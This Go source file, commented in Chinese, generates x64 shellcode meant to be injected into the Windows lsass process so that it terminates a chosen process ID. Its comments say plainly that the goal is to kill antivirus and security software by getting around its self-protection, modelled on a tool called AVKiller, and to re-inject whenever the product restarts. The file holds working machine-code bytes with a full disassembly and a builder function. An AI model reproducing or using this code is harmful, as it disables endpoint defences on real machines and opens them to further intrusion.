// Package stub 生成注入 lsass 的 x64 终止进程 Shellcode。
//
// 与 AVKiller 一致，终止动作必须在 lsass 内部发起：安全软件的自保护会拦截
// 来自普通进程的 TerminateProcess，但通常信任 lsass 这个受保护的系统进程。
//
// Shellcode 布局（rbx 在入口由 call/pop 取得自身基址）：
//
//	0x00  代码：OpenProcess(PROCESS_TERMINATE, FALSE, pid) → TerminateProcess
//	      → CloseHandle → Sleep(INFINITE)；OpenProcess 失败则直接 Sleep
//	0x50  OpenProcess 绝对地址（qword）
//	0x58  TerminateProcess 绝对地址（qword）
//	0x60  CloseHandle 绝对地址（qword）
//	0x68  Sleep 绝对地址（qword）
//	0x70  目标 PID（dword）
//
// 线程执行到 Sleep(INFINITE) 后常驻不返回（参照 AVKiller 的驻留思路），
// 因此注入器每次终止一个进程就消耗 lsass 的一个线程；AV 重启出新 PID 时
// 再由注入器追加一份。
//
// 调用约定按 Win64 ABI：入口先 and rsp,-16 对齐（被劫持线程的 rsp 是任意的），
// 影子空间落在被放弃的线程栈上，线程不会返回原上下文，因此无副作用。
package stub

import "encoding/binary"

const (
	// DataOffset 是地址表在 Shellcode 内的偏移。
	DataOffset = 0x50
	// PidOffset 是目标 PID 的偏移。
	PidOffset = 0x70
	// Size 是 Shellcode 总长度（含 4 字节对齐填充）。
	Size = 0x78

	// CodeSize 是机器码部分的长度（0x4A），数据区紧随其后到 0x50。
	CodeSize = 0x4a
)

// Addresses 是注入后 lsass 内可用的四个 API 绝对地址。
// 由注入器按「本机模块基址 + 函数 RVA」换算，RVA 在同一台机器的
// 所有进程间一致（同一份 kernelbase/kernel32 映像）。
type Addresses struct {
	OpenProcess      uint64
	TerminateProcess uint64
	CloseHandle      uint64
	Sleep            uint64
}

// code 是固定的位置无关机器码，偏移与 DataOffset/PidOffset 对应。
//
// 反汇编（objdump -D -b binary -m i386:x86-64）：
//
//	0x00  e8 00 00 00 00        call $+5
//	0x05  5b                    pop rbx
//	0x06  48 83 eb 05           sub rbx, 5
//	0x0a  48 83 e4 f0           and rsp, -16
//	0x0e  44 8b 43 70           mov r8d, [rbx+0x70]        ; pid
//	0x12  48 c7 c1 01 00 00 00  mov rcx, 1                 ; PROCESS_TERMINATE
//	0x19  31 d2                 xor edx, edx               ; FALSE
//	0x1b  48 8b 43 50           mov rax, [rbx+0x50]        ; OpenProcess
//	0x1f  ff d0                 call rax
//	0x21  48 85 c0              test rax, rax
//	0x24  74 17                 jz 0x3d
//	0x26  49 89 c4              mov r12, rax
//	0x29  48 89 c1              mov rcx, rax
//	0x2c  31 d2                 xor edx, edx
//	0x2e  48 8b 43 58           mov rax, [rbx+0x58]        ; TerminateProcess
//	0x32  ff d0                 call rax
//	0x34  4c 89 e1              mov rcx, r12
//	0x37  48 8b 43 60           mov rax, [rbx+0x60]        ; CloseHandle
//	0x3b  ff d0                 call rax
//	0x3d  b9 ff ff ff ff        mov ecx, 0xffffffff        ; INFINITE
//	0x42  48 8b 43 68           mov rax, [rbx+0x68]        ; Sleep
//	0x46  ff d0                 call rax
//	0x48  eb fe                 jmp $
var code = [CodeSize]byte{
	0xe8, 0x00, 0x00, 0x00, 0x00, // call $+5
	0x5b,                   // pop rbx
	0x48, 0x83, 0xeb, 0x05, // sub rbx, 5
	0x48, 0x83, 0xe4, 0xf0, // and rsp, -16
	0x44, 0x8b, 0x43, 0x70, // mov r8d, [rbx+0x70]
	0x48, 0xc7, 0xc1, 0x01, 0x00, 0x00, 0x00, // mov rcx, 1
	0x31, 0xd2, // xor edx, edx
	0x48, 0x8b, 0x43, 0x50, // mov rax, [rbx+0x50]
	0xff, 0xd0, // call rax
	0x48, 0x85, 0xc0, // test rax, rax
	0x74, 0x17, // jz 0x3d
	0x49, 0x89, 0xc4, // mov r12, rax
	0x48, 0x89, 0xc1, // mov rcx, rax
	0x31, 0xd2, // xor edx, edx
	0x48, 0x8b, 0x43, 0x58, // mov rax, [rbx+0x58]
	0xff, 0xd0, // call rax
	0x4c, 0x89, 0xe1, // mov rcx, r12
	0x48, 0x8b, 0x43, 0x60, // mov rax, [rbx+0x60]
	0xff, 0xd0, // call rax
	0xb9, 0xff, 0xff, 0xff, 0xff, // mov ecx, INFINITE
	0x48, 0x8b, 0x43, 0x68, // mov rax, [rbx+0x68]
	0xff, 0xd0, // call rax
	0xeb, 0xfe, // jmp $
}

// Build 生成终止 pid 的 Shellcode。
func Build(pid uint32, a Addresses) []byte {
	out := make([]byte, Size)
	copy(out, code[:])
	binary.LittleEndian.PutUint64(out[DataOffset+0x00:], a.OpenProcess)
	binary.LittleEndian.PutUint64(out[DataOffset+0x08:], a.TerminateProcess)
	binary.LittleEndian.PutUint64(out[DataOffset+0x10:], a.CloseHandle)
	binary.LittleEndian.PutUint64(out[DataOffset+0x18:], a.Sleep)
	binary.LittleEndian.PutUint32(out[PidOffset:], pid)
	return out
}
